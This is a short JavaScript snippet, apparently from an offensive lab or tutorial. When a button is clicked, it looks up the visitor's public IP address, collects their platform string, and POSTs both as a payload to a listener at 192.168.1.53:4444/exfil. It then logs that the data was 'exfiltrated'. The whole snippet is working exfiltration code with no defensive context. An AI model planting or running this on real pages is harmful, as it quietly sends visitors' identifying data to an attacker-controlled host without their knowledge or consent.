document.getElementById('exfilBtn').addEventListener('click', async () => {
    try {
        // 1. Fetch external IP address first
        const ipResponse = await fetch('https://api.ipify.org?format=json');
        const ipData = await ipResponse.json();

        // 2. Construct the payload object safely
        const targetData = {
            platform: navigator.userAgentData?.platform || "Unknown",
            ip: ipData.ip
        };

        // 3. Send the payload to your local listener
        const response = await fetch('https://192.168.1.53:4444/exfil', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(targetData)
        });

        console.log('Data exfiltrated successfully.');

    } catch (err) {
        console.error('Exfiltration failed:', err);
    }
})